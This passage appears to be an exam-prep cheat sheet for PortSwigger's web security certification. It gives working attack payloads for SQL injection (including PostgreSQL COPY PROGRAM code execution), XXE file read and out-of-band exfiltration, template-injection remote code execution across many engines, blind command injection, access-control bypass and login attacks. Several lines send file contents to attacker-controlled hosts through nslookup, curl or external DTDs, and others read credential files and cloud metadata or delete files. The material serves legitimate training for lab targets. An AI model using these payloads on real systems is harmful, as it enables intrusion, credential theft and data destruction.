DROP TABLE IF EXISTS cmd; CREATE TABLE cmd(o text);
COPY cmd FROM PROGRAM 'cat /home/carlos/secret';
SELECT string_agg(o, E'\n') FROM cmd;
-- one-shot / OOB variant
COPY (SELECT '') TO PROGRAM 'cat /home/carlos/secret > /var/www/html/o.txt';
```

**OOB to Collaborator** (PostgreSQL is hard — needs one of these)
```sql
-- dblink extension (if present): triggers a DNS lookup of the host
SELECT dblink_connect('host=DATA.COLLAB user=x password=x dbname=x');
-- superuser COPY PROGRAM (also gives RCE)
COPY (SELECT '') TO PROGRAM 'nslookup `cat /home/carlos/secret`.COLLAB';
```

**Modify data (stacked, if driver allows)**
```sql
'; UPDATE users SET password='x' WHERE username='administrator'-- -
'; ALTER USER current_user WITH SUPERUSER-- -     -- if you have the right
```

> Order on the exam: extract creds (string_agg) → if superuser, go for `COPY FROM PROGRAM` RCE or `pg_read_file` to read /home/carlos/secret (Stage 3). Confirm superuser with `current_setting('is_superuser')` before wasting time on file/RCE paths.

### ORDER BY / sort-parameter injection

Sort params (`?sort=`, `?order=`, `?organize_by=`) land in an `ORDER BY` clause — NOT a string. Two consequences: UNION is impossible (ORDER BY is the last clause of the query), and there is no quote to close (drop the `'`). If the app shows DB errors, error-based is the channel.

```sql
-- input appended after "ORDER BY col ASC": add a second sort key
,(SELECT CASE WHEN (<cond>) THEN 1 ELSE 2 END)-- -                                   -- boolean via row order (slow)
,(SELECT CAST((SELECT string_agg(username||':'||password,',') FROM users) AS int))-- -  -- error leak (PostgreSQL)

-- "parameter replace" (the whole value is the expression, e.g. sqlmap-style):
organize_by=(SELECT CAST((SELECT password FROM users WHERE username='administrator') AS int))
```

> PostgreSQL `CAST(<text> AS int|numeric)` throws "invalid input syntax" containing the value. No `'`, no UNION. MSSQL `CONVERT(int,(SELECT ...))`, MySQL error-based `EXTRACTVALUE`.

### SQL Injection — Quick Decision Tree

```
Parameter reaches a query?
  ├── ' → error or changed response? ──────────── injection confirmed
  ├── no error → ' AND 1=1-- - vs ' AND 1=2-- - → boolean difference?
  └── still nothing → time payload / OOB probe

Context?
  ├── string   → close the quote, comment the tail
  ├── numeric  → no quote; confirm with 2-1
  ├── ORDER BY → no UNION → ORDER BY (CASE WHEN ... THEN a ELSE b END)
  └── INSERT   → balance the remaining columns

Fingerprint  (read the error text FIRST — it is free)
  ├── FROM dual required   → Oracle
  ├── # comment works      → MySQL
  ├── 'a'+'b' concatenates → Microsoft
  └── 'a'||'b' + version() → PostgreSQL

Output channel?
  ├── query results rendered in HTML?  → UNION
  │     └── 1. column count (ORDER BY, or UNION NULL if errors hidden)
  │         2. which column is a string
  │         3. information_schema / all_tables → columns → data
  ├── DB errors shown verbatim?        → error-based  ← fastest blind channel
  ├── generic 500 vs 200 difference?   → conditional errors
  ├── page content differs on T/F?     → blind boolean  (binary search, ffuf)
  ├── nothing differs, but latency can → time-based     (10s, script it)
  └── nothing at all                   → OOB / Collaborator  ← always try, often the only channel

Got data?
  └── crack hashes → reuse creds → check for stacked queries → file read/write → RCE
```

**Always check before attacking:**
- Exact target username — find it in HTML/source/errors, don't guess
- Oracle identifiers are **UPPERCASE** in metadata tables
- MySQL comments need `-- ` (with space) or `#`
- Strip DBMS-specific syntax you don't need (`FROM dual` on MySQL works, but breaks on Microsoft)

---

## XXE — XML External Entity

**When to look for it:** any endpoint that accepts XML input — `Content-Type: application/xml`, `text/xml`, SOAP endpoints, SVG upload, DOCX/XLSX/ODT upload, GraphQL with XML variables.

> Always check what `Content-Type` the app accepts. Sometimes a JSON endpoint also parses XML if you switch the header.

### Detection

Send valid XML first — see how the app responds. Then inject entity:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [<!ENTITY xxe "TESTSTRING">]>
<root><data>&xxe;</data></root>
```

If `TESTSTRING` appears in the response → entity injection works → escalate to SYSTEM entity.

### File Read

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

**Common target files:**
```
/etc/passwd                         -- user enumeration
/etc/hosts                          -- internal network map
/etc/shadow                         -- hashed passwords (needs root)
/home/<user>/.ssh/id_rsa            -- SSH private key
/root/.ssh/id_rsa
/proc/self/environ                  -- environment variables (secrets, tokens)
/proc/self/cmdline                  -- running process command
/var/www/html/config.php            -- DB credentials
/app/config/database.yml            -- Rails DB config
/app/.env                           -- dotenv secrets
C:\Windows\win.ini                  -- Windows confirmation
C:\inetpub\wwwroot\web.config       -- IIS credentials
```

> If the file content appears in an error message like `"Invalid product ID: <file content>"` — that's a win. The app is reflecting your entity value into its error response.

### XXE to SSRF

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><data>&xxe;</data></root>
```

> Same as SSRF — use XXE as the transport. Pivot to internal services, metadata APIs, cloud IMDS.

### Blind XXE via OOB (Out-of-Band)

When file content doesn't reflect in response — exfiltrate via DNS/HTTP to attacker server.

#### Simplest OOB — just trigger an interaction (DNS/HTTP)

Goal of this lab type is only to make the parser **reach out to Collaborator** (not to read a file yet). Point the entity at your Collaborator URL — `file://` does NOT cause a lookup, `http://` does.

```http
POST /product/stock HTTP/2
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % xxe SYSTEM "http://COLLAB-ID.oastify.com">
  %xxe;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

**Reading the errors — they tell you which entity type to use:**

| Response | Meaning | Do |
|---|---|---|
| `Entities are not allowed for security reasons` | General entities (`&xxe;`) blocked | Switch to **parameter** entity (`% xxe` + `%xxe;` inside the DTD) ← payload above |
| `... parsing error` **after** sending the parameter-entity payload | **EXPECTED — not a failure.** The parser fetched the URL (DNS+HTTP already fired ✅) then tried to parse Collaborator's HTTP response as DTD and choked | **Ignore it. Poll Collaborator** — the interaction is there and the lab is solved |

> KEY INSIGHT: with an **external parameter entity**, the lookup happens *during* parsing, *before* the parse fails. A parse error in the response + a Collaborator DNS/HTTP hit = **success**. Always check the Collaborator tab before "fixing" the error.
>
> Gotchas: `%name;` (parameter) is referenced only **inside the DTD**; `&name;` (general) only in the **body** — never mix them. Copy a **fresh** Collaborator payload each attempt (old ones are easy to re-poll by mistake). Keep `Content-Type: application/xml`.

#### File-content exfil (two-stage, external DTD)

When file content doesn't reflect AND you need the actual bytes out-of-band.

**Step 1 — host malicious DTD on attacker (Burp Collaborator or own server):**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<attacker>/?x=%file;'>">
%eval;
%exfil;
```

**Step 2 — in the XXE payload, load the external DTD:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://<attacker>/evil.dtd">
  %dtd;
]>
<root><data>test</data></root>
```

> On BSCP exam — use Burp Collaborator for OOB. Check Collaborator tab for incoming DNS/HTTP interactions.
> **Objective "Read and submit the contents of /etc/hostname"** = this exact technique: point `%file` at `file:///etc/hostname`, read the value from the `?x=` of the Collaborator **HTTP** interaction, paste it into the lab's Submit box.

#### Error-based exfil (no exploit server / read file in the error message)

When outbound HTTP to an exploit server is blocked but the parser returns verbose errors. Load a non-existent file path built from the target file — the contents appear in the error response:
```xml
<!-- host on exploit server, or inline if local DTD trick available -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
> The parser tries to open `file:///nonexistent/<contents-of-passwd>` → fails → prints the whole path (with the file contents) in the error. In-band, no Collaborator needed.

#### Repurposing a local DTD (no outbound at all)

When you cannot reach an external exploit server AND general entities are blocked. Reuse a DTD file already on the server, redefining one of its internal parameter entities to do the exfil. First find a local DTD (common one on Linux hosts with GNOME):
```
file:///usr/share/yelp/dtd/docbookx.dtd   → internal entity: ISOamso
```
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE message [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<message>any</message>
```
> How it works: load the local DTD, but **override** the `ISOamso` parameter entity it defines with your own malicious version before the DTD uses it. Error-based exfil then leaks the file in the response. Finding the right local DTD + internal entity name is the only hard part — `docbookx.dtd` / `ISOamso` is the PortSwigger lab's known-good pair.

#### Self-hosted DTD via the app's own file upload (no exploit server at all)

When there is no exploit server AND no known local DTD, but the app has a **file-upload feature that stores files at a predictable URL on localhost** (e.g. feedback screenshots, avatars). Upload your malicious DTD as a "screenshot", then reference it over `http://localhost/...` from the XXE. The DTD lives on the target, so no outbound connection is needed.

**Step 1 — upload the DTD as a file.** Put the error-based exfil chain in the uploaded file; set a filename ending `.dtd`:
```
Content-Disposition: form-data; name="screenshot"; filename="xxe.dtd"
Content-Type: application/octet-stream

<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///noname/%file;'>">
%eval;
%exfil;
```
The upload response tells you where it landed:
```json
{"ticketNumber":7,"screenshotLocation":"http://localhost:PORT/feedback/screenshots/7.dtd"}
```

**Step 2 — reference that local URL as an external parameter entity** in the vulnerable XML endpoint:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://localhost:PORT/feedback/screenshots/7.dtd"> %xxe;]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```
> The parser fetches the DTD from the target itself (`localhost`), runs the chain, tries to open `file:///noname/<contents-of-passwd>` → fails → leaks the file contents in the verbose error. Same error-based idea as above, but the DTD is self-hosted on the victim, so it works even with zero outbound access and no suitable local DTD. The `.dtd` extension on the uploaded filename is what matters, not its declared Content-Type. Use the exact `screenshotLocation`/port the upload returns.

### XInclude — when you cannot add a DOCTYPE

Use when your input lands in only ONE field of a server-side XML document you do not control (no DOCTYPE = classic entities impossible). XInclude works at the element level.

```xml
<!-- detect / SSRF (Burp flags "out-of-band resource load") -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://COLLAB/"/></foo>

<!-- file read (parse="text" so non-XML content does not break the parser) -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///home/carlos/secret" parse="text"/></foo>
```

> XInclude = SSRF + REFLECTED file read only. It has no parameter entities, so it cannot OOB-exfil file CONTENT to Collaborator. "Request reached Collaborator" (SSRF) is not "file content reached Collaborator" (exfil). For blind content exfil you need DOCTYPE + an external DTD (see Blind XXE via OOB above).

### XXE via File Upload

If app accepts SVG, DOCX, XLSX, ODT, PDF-with-XML — inject XXE into the file.

**SVG example:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

Upload as `.svg` → if app renders it server-side (ImageMagick, Batik) → file content appears in rendered output.

**DOCX/XLSX:**
```bash
# unzip the docx
unzip document.docx -d /tmp/docx_extracted

# inject into word/document.xml
# add entity declaration at top, reference in body

# rezip
cd /tmp/docx_extracted && zip -r ../evil.docx .
```

### WAF / Filter Bypass

```xml
<!-- UTF-16 encoding bypass -->
<?xml version="1.0" encoding="UTF-16"?>

<!-- Parameter entity bypass (when direct entities blocked) -->
<!DOCTYPE root [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  %xxe;
]>

<!-- Using PUBLIC instead of SYSTEM -->
<!ENTITY xxe PUBLIC "any" "file:///etc/passwd">

<!-- Schema-based XXE (XSD) — sometimes parsed when XML entities are not -->
<?xml-stylesheet type="text/xsl" href="file:///etc/passwd"?>

<!-- Nested entities via external DTD (when local % entities are blocked) -->
<!-- host external DTD → reference from payload -->
```

### XXE Methodology — Quick Decision Tree

```
App accepts XML?
  ├── YES → inject entity, check if reflected
  │     ├── Reflected → File Read / SSRF → done
  │     └── Not reflected → try OOB → Collaborator DNS/HTTP
  └── NO → check file upload (SVG/DOCX/XLSX)
            └── try encoding bypass (UTF-16, PUBLIC, stylesheet)
```

---

## SSTI — Server-Side Template Injection

**When to look for it:** any user value rendered back with surrounding server text — names, greetings, email/notification templates, custom pages, error messages, salutations. Stage 3 (RCE / file read). Signal: a math expression evaluates server-side.

### Detection — make math evaluate
```
${7*7}      {{7*7}}      <%= 7*7 %>      #{7*7}      ${{7*7}}      *{7*7}      @(7*7)
```
`49` returned = SSTI. Then fingerprint. Polyglot that errors differently per engine:
```
${{<%[%'"}}%\
```

### Fingerprint the engine
| Probe                                                                | Result      | Engine                                                        |
| -------------------------------------------------------------------- | ----------- | ------------------------------------------------------------- |
| `{{7*7}}`                                                            | 49          | Jinja2 / Twig / Handlebars-family                             |
| `{{7*'7'}}`                                                          | 7777777     | Jinja2 (Python)                                               |
| `{{7*'7'}}`                                                          | 49          | Twig (PHP)                                                    |
| `${7*7}`                                                             | 49          | Freemarker / Velocity (Java), Thymeleaf                       |
| `<%= 7*7 %>`                                                         | 49          | ERB (Ruby)                                                    |
| `#{7*7}`                                                             | 49          | Ruby (Slim/other), Thymeleaf expression                       |
| `{{config}}` / `{{settings}}`                                        | object dump | Jinja2 / Django                                               |
| `${T(java.lang.Runtime)}`                                            | class ref   | Spring/Freemarker (Java)                                      |
| `{{7*'7'}}`→7777777 **but** `{%...%}` blocks work & `import` allowed | 7777777     | Tornado (Python) — confirm via `{% import os %}` not erroring |

### Exploitation per engine
```python
# Jinja2 (Python / Flask)
{{ cycler.__init__.__globals__.os.popen('cat /home/carlos/secret').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
# information disclosure via a user-supplied object (no direct RCE): read attributes
{{ someObject.__class__.__mro__ }}

# Twig (PHP)
{{ ['cat /home/carlos/secret'] | filter('system') }}
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}

# Freemarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("cat /home/carlos/secret") }

# Velocity (Java)
#set($e="e")#set($rt=$e.getClass().forName("java.lang.Runtime"))
$rt.getRuntime().exec("cat /home/carlos/secret")

# ERB (Ruby)
<%= system("cat /home/carlos/secret") %>
<%= `cat /home/carlos/secret` %>

# Tornado (Python) — import the module INSIDE the template, os is not predefined
{% import os %}{{ os.popen("id").read() }}
{% import os %}{{ os.system("rm /home/carlos/morale.txt") }}
{% import subprocess %}{{ subprocess.check_output("id", shell=True) }}

# Handlebars (Node) — full chain. Change only the command in this.push. URL-ENCODE the whole thing before sending (Ctrl+U).
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}

# Handlebars one-liner (same chain, easier to paste + URL-encode)
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('rm /home/carlos/morale.txt');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```
> Lab: *SSTI in an unknown language with a documented exploit* (Handlebars). Confirm with `{{this}}`, then send this URL-encoded. `rm /home/carlos/morale.txt` = delete; swap to `cat /home/carlos/secret` etc. for read.

### Tornado (Python) — text context vs code context
Tornado has **no pre-imported `os`** (so `{{ os.system(...) }}` → `'os' is not defined`), but you can import modules in the template itself with the `{% import %}` statement block. `{% ... %}` = run code (no output), `{{ ... }}` = output a Python expression.

**Text context** — your input is rendered as its own template fragment. Use directly:
```
{% import os %}{{ os.popen("id").read() }}
{% import os %}{{ os.system("rm /home/carlos/morale.txt") }}
```

**Code context** — your input is injected *inside* an existing `{{ ... }}` expression (e.g. a preferred-name field rendered as `{{ user.name }}`). You must break out of that expression before opening a statement block, or you get nested-block / `SyntaxError`.

Error map seen in the exam:
- `SyntaxError: invalid syntax ... _tt_tmp = % import os %}` → your `{%` got nested inside `{{ }}`. You're in **code context** — break out first.
- `ParseError: Empty expression` → you broke out with a bare `}}`, leaving the original `{{ }}` empty. Tornado forbids empty expressions — put a dummy value in it.

**Working code-context payload** (dummy `7` keeps the first expression non-empty):
```
7}}{% import os %}{{ os.popen("id").read() }}
7}}{% import os %}{{ os.system("rm /home/carlos/morale.txt") }}
```
Renders as `{{ 7}}{% import os %}{{ os.popen("id").read() }} }}` → prints `7`, runs the import, prints the output; the trailing ` }}` is harmless literal text. If that trailing `}}` ever errors, comment it out with a Tornado comment: append `{# #}`.

Sending as a URL parameter — encode: `}}`→`%7d%7d`, space→`%20`, `/`→`%2f`, `{`→`%7b`, `%`→`%25`.
Confirm you've escaped the expression context: `7}}{{7*7}}` → look for `49`.

### Ruby — ERB / Slim / Liquid exploitation

ERB (Rails default) is **unsandboxed** → `<%= %>` runs arbitrary Ruby, so RCE is direct. Slim/Haml use `#{...}` interpolation. Liquid is sandboxed and needs a gadget/filter.

**Fingerprint it's Ruby (not a PHP/ERB lookalike):**
```erb
<%= 7*7 %>        → 49       ERB / Erubi / Erubis
<%= 'a'*3 %>      → aaa       Ruby string*int = repeat → Ruby confirmed
<%= File %>       → File      a Ruby constant resolves
#{7*7}            → 49        Slim / Haml / any Ruby-string interpolation context
```

**ERB — direct RCE** (any exec primitive; `<%= %>` outputs, `<% %>` runs silently):
```erb
<%= system('id') %>                 # runs cmd, prints true
<%= `id` %>                         # backticks → returns stdout
<%= %x(id) %>                       # %x() = backticks
<%= IO.popen('id').read %>          # cleanest captured output
<%= Open3.capture2('id')[0] %>
```

**ERB — file read** (Stage 3 secret):
```erb
<%= File.read('/home/carlos/secret') %>
<%= IO.read('/home/carlos/secret') %>
<%= `cat /home/carlos/secret` %>
<%= File.open('/etc/passwd').read %>
```

**`#{...}` interpolation context** (input lands inside a Ruby string, e.g. `"Hello #{name}"`) — no tags needed:
```ruby
#{7*7}
#{system('id')}
#{`cat /home/carlos/secret`}
#{File.read('/home/carlos/secret')}
```

**Sandbox escape** (Liquid, or Rails with a method blacklist) — reach `Kernel` by class traversal / `send`:
```ruby
<%= Object.const_get('Kernel').system('id') %>
<%= self.class.send(:eval, 'system("id")') %>       # send() bypasses method filters
{{ settings }} / {{ config }}                        # Liquid: dump config object first
```

**Blind → OOB / time** (nothing reflects):
```erb
<%= system('nslookup `whoami`.COLLAB') %>
<%= `curl https://COLLAB/?x=$(cat /home/carlos/secret | base64 | tr -d =)` %>
<%= `sleep 10` %>                                    # time confirm
```

> Exam flow: `<%= 7*7 %>`→49 → go straight to `<%= system('id') %>` → then `<%= File.read('/home/carlos/secret') %>`. ERB is unsandboxed, so the `Object.const_get`/`send` traversal is only needed for **Liquid** or a filtered setup — don't reach for it first.

### Tooling
```bash
python3 /usr/share/sstimap/sstimap.py -u 'https://TARGET/?name=x' --os-cmd 'cat /home/carlos/secret'
python3 /usr/share/sstimap/sstimap.py -u URL --os-shell
```

> If direct RCE is blocked (sandbox), fall back to file read or information disclosure (dump config/env objects) — still enough to win Stage 3 if the secret is reachable.

### SSTI — Quick Decision Tree
```
Reflected value with server-side context?
  └── {{7*7}} / ${7*7} → 49 ?
        ├── no  → not SSTI (maybe client-side only)
        └── yes → fingerprint ({{7*'7'}} split Python vs PHP; ${} = Java; <%= %> = Ruby)
                  → engine RCE payload above  (or SSTImap --os-cmd)
                  → Python engine? Jinja2 ({{...__globals__...}}) vs Tornado ({% import os %})
                  → Tornado + "os is not defined" → import in-template; nested/empty-expr error → code context, break out: 7}}{% import os %}{{ os.popen("id").read() }}
                  → sandboxed? read file / dump config object instead
```

---

## Command Injection

**When to look for it:** any value that could reach a shell — ping/traceroute/nslookup tools, file converters, image/PDF processors, backup/export features, feedback forms that email, filename handling. Stage 3. Most exam cases are **blind** with OOB exfil.

### Separators / injection syntax
```
; id              # command terminator (Unix)
| id              # pipe
|| id             # OR (runs if first fails)
& id              # background (Windows/Unix)
&& id             # AND
`id`              # backticks (command substitution)
$(id)             # command substitution
%0a id            # newline (URL-encoded)
\n id             # newline
```

### Detection
```
# direct output
& whoami &        ;  | whoami  ;  `whoami`
# blind — time
& ping -c 10 127.0.0.1 &      ;  & sleep 10 &      ;  `sleep 10`      ;  $(sleep 10)
# Windows time
& ping -n 10 127.0.0.1 &
```

### Blind OOB detection (DNS via Collaborator)
```
& nslookup COLLAB &
; nslookup COLLAB
| nslookup `whoami`.COLLAB |
`nslookup COLLAB`
$(nslookup COLLAB)
x||nslookup x.COLLAB||            # compact: || runs cmd when the first token fails. e.g. email=x||nslookup+x.COLLAB||
x|nslookup x.COLLAB|
```

### Blind OOB data exfiltration (read the secret over DNS)
```
# $(...) is more reliable than backticks (backticks often filtered/mangled). Prefer $().
& nslookup -q=cname $(whoami).COLLAB &
& nslookup -q=cname $(cat /home/carlos/secret).COLLAB &
# backtick equivalents (fallback):
& nslookup `whoami`.COLLAB &
& nslookup `cat /home/carlos/secret`.COLLAB &
```
> **URL-ENCODE before sending** (the #1 reason it "doesn't work"). In a form/URL param the `&` separators split the field → only the prefix reaches the server. Select → Ctrl+U so `&`→`%26`, space→`%20`, `=`→`%3D`, `$(`→`%24%28`. Example message value in a feedback form:
```
message=%26%20nslookup%20-q%3Dcname%20%24%28whoami%29.COLLAB%20%26
```
> One DNS label max 63 chars, no dots/spaces/special. If the data has illegal chars, encode and chunk:
```
& nslookup $(cat /home/carlos/secret | base32 | tr -d '=' | head -c 63).COLLAB &
```

### Output redirection fallback (no OOB, no direct output)
```
# write to a web-served directory, then fetch it
& whoami > /var/www/images/out.txt &      →  GET /image?filename=out.txt
```

### Filter bypass
```
# spaces blocked
cat</etc/passwd           ${IFS}            {cat,/etc/passwd}            cat$IFS$9/etc/passwd
# keyword blocked (break the word)
w'h'o'am'i      wh''oami      who$@ami      c\at /et\c/pa\sswd
# base64 the whole command
echo Y2F0IC9ob21lL2Nhcmxvcy9zZWNyZXQ= | base64 -d | bash
```

### Command Injection — Quick Decision Tree
```
Input reaches a shell (tool/converter/filename)?
  ├── output shown     → ; whoami ;  → ; cat /home/carlos/secret ;
  ├── no output, timing→ & ping -c10 127.0.0.1 &  confirms  → OOB DNS
  └── OOB only (common)→ & nslookup -q=cname $(cat /home/carlos/secret).COLLAB &   (URL-encode: &→%26)
Filtered? → ${IFS} for space, quote-break the keyword, or base64|bash. Backticks filtered? use $().
```

---

# Broken Access Control

**When to look for it:** any restricted endpoint, admin panel, user-specific resource, or action that modifies data.

---

## IDOR — Insecure Direct Object Reference

User-controlled input references an object directly — change the ID, get someone else's data.

```
GET /account?id=123      → change to id=124 → another user's data
GET /invoice/1337        → change to /invoice/1338
POST /delete {"id": 5}   → change id to another user's resource
```

**Where to look:**
```
- Numeric IDs in URL params, body, cookies
- GUIDs/UUIDs — less obvious but still worth testing
- Indirect references — username, email, order number
- Encoded values — base64 decode first, then tamper
```

**Autorize setup for IDOR:**
```
1. Log in as User A → copy session token
2. Paste token into Autorize
3. Browse as User B
4. Autorize replays every request with User A token
5. "Bypassed!" = User A can access User B's resource
```

---

## Privilege Escalation

### Vertical — access higher privilege functionality

```
Regular user → admin panel
Member → staff actions
User → /admin endpoint
```

**Common vectors:**
```
- Hidden admin parameters: ?admin=true, ?role=admin, ?isAdmin=1
- Role in JWT payload → change sub/role claim
- Cookie value → decode, tamper, re-encode
- Request body parameter → "role": "user" → "role": "admin"
```

### Horizontal — access another user's same-level resources

```
User A → reads/modifies User B's data (same role, different account)
Org A  → reads/modifies Org B's data (multi-tenancy bypass)
```

---

## Access Control Bypass Techniques

### 1. HTTP Method Tampering

Some endpoints enforce access control only on specific methods.

```http
GET /admin/deleteUser?username=carlos    → 403
POST /admin/deleteUser?username=carlos   → 403
POSTX /admin/deleteUser?username=carlos  → 200  ← arbitrary method bypass
```

Try: `GET → POST → PUT → DELETE → PATCH → HEAD → OPTIONS → POSTX → RANDOMMETHOD`

---

### 2. URL Override Headers

Reverse proxy sits between browser and backend. Some proxies pass URL override headers to backend — backend processes the overridden URL while proxy sees the original.

```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin/deleteUser?username=carlos
```

Backend processes `/admin/deleteUser` while the proxy only sees `GET /` (allowed).

**How to find which header works:**
```
- Check Server/X-Powered-By headers → google "[framework] URL override header"
- Run Param Miner → Guess headers → finds hidden supported headers automatically
- Try all common variants:
```

```
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Override-URL: /admin
X-Forwarded-For: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
X-Real-IP: 127.0.0.1
```

> The key insight: think about the infrastructure between you and the backend — not just the endpoint itself. Reverse proxy = potential URL override support.

---

### 3. Referer Header Bypass

Some backends check the `Referer` header to verify the request came from a legitimate page — not the actual user's permissions.

```http
GET /admin/deleteUser?username=carlos HTTP/1.1
Referer: https://target.com/admin
```

If the backend only checks that Referer contains `/admin` — you bypass auth by spoofing it.

---

### 4. Hidden Parameters

Confirmation dialogs and sensitive actions often use hidden parameters that aren't visible in the UI.

```
POST /account/update
Body: username=carlos&confirmed=true    ← hidden param controls the action
```

**How to find:**
```
- Param Miner → Guess params on every sensitive endpoint
- Check JS source for parameter names
- Compare requests before/after confirmation dialogs
```

---

## Authorization Matrix — Testing Template

Build this for every engagement with multiple roles:

```
Endpoint                  | Role A (low) | Role B (high) | Org A | Org B
GET /api/users            |   Expected   |   Expected    |  200  |  403?
POST /api/admin/delete    |     403      |      200      |  403  |  403
GET /api/invoices/{id}    |   Own only   |      All      |  Own  |  Own
```

Every cell where you expect 403 but get 200 = finding.

---

## Access Control — Quick Decision Tree

```
Restricted endpoint/resource?
  ├── Try direct access without auth → 401/403?
  │     ├── Add X-Original-URL header → bypass?
  │     ├── Change HTTP method → bypass?
  │     └── Add Referer: /admin header → bypass?
  ├── Authenticated but wrong role?
  │     ├── Hidden param: ?admin=true, ?role=admin
  │     ├── Tamper JWT role/sub claim
  │     └── Tamper cookie/session value
  └── Same role, different user/org?
        ├── Change numeric ID in URL/body/cookie
        ├── GUID/UUID → still worth trying
        └── Autorize → automate across all accounts
```

---

# Authentication & Session

## Authentication Bypass

**When to look for it:** login, registration, 2FA, "stay logged in", account recovery. Stage 1 (get any account) — username is DISCOVERED, not assumed.

### Username enumeration
```
# signal: different response text / status / redirect / TIMING between valid vs invalid user
# a long password amplifies a timing difference (valid user → expensive hash check)
# also: account-lock message, registration "already taken", different error wording
```
Wordlists: `../../toolkit/wordlists/usernames.txt`, `../../refs/.../wordlists/burp-usernames.txt`.

### Password brute force
```
# Intruder cluster bomb (username x password) or pitchfork
# IP-block bypass: add per request  X-Forwarded-For: <random>
# account-lock: reset the counter by interleaving a valid login, or lock-on-valid-user enum
# Turbo Intruder for speed: ../../toolkit/tools/turbo_intruder_bruteforce.py
```

### Stay-logged-in cookie
```
# often base64(username:md5(password)) or similar — decode, brute offline
echo <cookie> | base64 -d
# then hashcat the hash, or forge once you know the scheme
```

### 2FA bypass
```
# logic: complete step 1 (user/pass), then CHANGE the username before submitting the 2FA code
# brute the 4-digit code: macro keeps the per-session state; Turbo Intruder
# skip: navigate directly to the post-2FA page (/account) — is the code actually enforced?
# response tamper: 2FA verify returns {"success":false} → flip to true (client-trusted)
```

### Other logic bypasses
```
# truncation / normalisation: register "admin " or "admin@x.com " to collide with admin
# password reset: see Password Reset Flaws
# flawed state machine: see Business Logic
```

### Authentication — Quick Decision Tree
```
Login present?
  ├── enumerate username (response/timing/lock) → confirm target exists
  ├── brute password (XFF rotate to beat IP lock)
  ├── 2FA present? → change-username-after-step-1, brute code, or direct-nav skip
  └── stay-logged-in cookie → decode, crack offline
```

## JWT Attacks

**When to look for it:** any cookie or Authorization header starting with `eyJ` — that's Base64 encoded JSON = JWT.

```bash
# Decode manually
echo 'eyJraWQiOiJ...' | cut -d. -f1 | base64 -d 2>/dev/null  # header
echo 'eyJraWQiOiJ...' | cut -d. -f2 | base64 -d 2>/dev/null  # payload
```

### JWT Structure
```
header.payload.signature
eyJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLiJ9  ← Base64({"alg":"HS256","kid":"..."})
.eyJzdWIiOiJ3aWVuZXIifQ                ← Base64({"sub":"wiener","exp":...})
.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV   ← signature
```

### Algorithms
| alg | Type | Attack |
|-----|------|--------|
| HS256/HS384/HS512 | Symmetric (shared secret) | Brute force secret, kid injection |
| RS256/RS384/RS512 | Asymmetric (private/public) | Algorithm confusion (RS256→HS256) |
| none | No signature | Remove signature entirely |

---

### Attack 1 — kid Header Path Traversal

**When:** `kid` in header looks like a UUID or filepath, algorithm is HS256.

**Idea:** `kid` tells the server where to find the verification key. If the server reads a file at that path — point it to `/dev/null` → key = null byte → sign it yourself.

```
